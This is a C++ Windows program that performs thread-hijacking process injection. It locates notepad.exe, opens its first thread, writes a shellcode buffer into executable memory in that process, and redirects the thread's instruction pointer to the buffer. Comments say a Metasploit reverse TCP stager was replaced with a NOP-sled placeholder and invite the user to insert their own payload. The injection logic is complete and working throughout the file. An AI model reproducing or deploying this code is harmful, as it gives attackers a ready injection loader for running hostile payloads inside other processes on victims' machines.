#include <iostream>
#include <windows.h>
#include <tlhelp32.h>
#include	<stdio.h>	
using namespace std;
// NOTE: Placeholder NOP sled — replace with your own payload in an authorized lab environment.
// The original shellcode (a Metasploit reverse TCP stager) has been removed for safe public distribution.
const unsigned char shellcode[] = {
    // 64-byte NOP sled placeholder
    "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
    "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
    "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
    "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
};
size_t shellSize = sizeof(shellcode) - 1;	

DWORD FindTargetProcess(const wchar_t* processName) {
	HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (snapshot == INVALID_HANDLE_VALUE)
		return 0;

	PROCESSENTRY32W entry;                   // Use wide version explicitly
	entry.dwSize = sizeof(PROCESSENTRY32W);  // Match structure type

	DWORD pid = 0;

	if (Process32FirstW(snapshot, &entry)) { // Use wide API
		do {
			// Case-insensitive compare (better for Windows process names)
			if (_wcsicmp(entry.szExeFile, processName) == 0) {
				pid = entry.th32ProcessID;
				break;
			}
		} while (Process32NextW(snapshot, &entry)); // Use wide API
	}

	CloseHandle(snapshot);
	return pid;
}

DWORD FindThreadProcess(DWORD pid) {
	HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0); // Get all threads in the system
	if (snapshot == INVALID_HANDLE_VALUE) return 0; 
	
	THREADENTRY32 entry;
	entry.dwSize = sizeof(THREADENTRY32); // Initialize size for thread entry
	
	DWORD threadId = 0;
	if (Thread32First(snapshot, &entry)) { // Iterate through threads
		do {
			if (entry.th32OwnerProcessID == pid) { // Check if thread belongs to target process
				threadId = entry.th32ThreadID; // Get thread ID
				break; // Stop after finding the first thread
			}
		} while (Thread32Next(snapshot, &entry)); // Move to next thread
	}

	CloseHandle(snapshot);
	return threadId; // Return found thread ID (or 0 if not found)
}

void HijackThread(DWORD pid, DWORD tid) {
	HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid); // Open target process with all access rights
	HANDLE hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, tid); // Open target thread with all access rights
	if (hProcess == NULL || hThread == NULL) {
		printf("Failed to open process or thread. Error: %d\n", GetLastError());
		return;
}


	LPVOID remoteShellcode = VirtualAllocEx(hProcess, NULL, shellSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE); // Allocate memory in target process for shellcode
	WriteProcessMemory(hProcess, remoteShellcode, shellcode, shellSize, NULL); // Write shellcode to allocated memory in target process

	SuspendThread(hThread); // Suspend target thread to prepare for hijacking

	// Get thread context to modify instruction pointer (RIP) to point to our shellcode
	CONTEXT ctx;
	ctx.ContextFlags = CONTEXT_FULL; // Specify we want full context (registers, flags, etc.)
	GetThreadContext(hThread, &ctx); // Retrieve current thread context

#ifdef _WIN64
	ctx.Rip = (DWORD64)remoteShellcode; // Set instruction pointer to our shellcode (64-bit)

#else
	// Redirect execution to shellcode for 32-bit (EIP)
	ctx.Eip = (DWORD)remoteShellcode; // Set instruction pointer to our shellcode (32-bit)

#endif	
	SetThreadContext(hThread, &ctx); // Update thread context with modified instruction pointer
	
	ResumeThread(hThread); // Resume thread to execute our shellcode
	
	printf("[+] Thread hijacked successfully!\n");
	
	CloseHandle(hThread); // Clean up handles
	CloseHandle(hProcess);
}

int main() {
	//Target process 'notepad.exe'
	DWORD pid = FindTargetProcess(L"notepad.exe"); // Use wide string literal for process name
	if(!pid) {
		printf("[-] Target process not found.\n");
		return -1;
	}

	printf("[+] Found target process with PID: %d\n", pid);

	//Find First Thread of the target process
	DWORD tid = FindThreadProcess(pid); // Get thread ID of target process
	if(!tid) {
		printf("No threads found in target process.\n");
		return -1;
	}

	printf("[+] Found target thread with TID: %d\n", tid);
	//Hijack the thread
	HijackThread(pid, tid); // Perform thread hijacking to execute shellcode in target process
	
	return 0;
}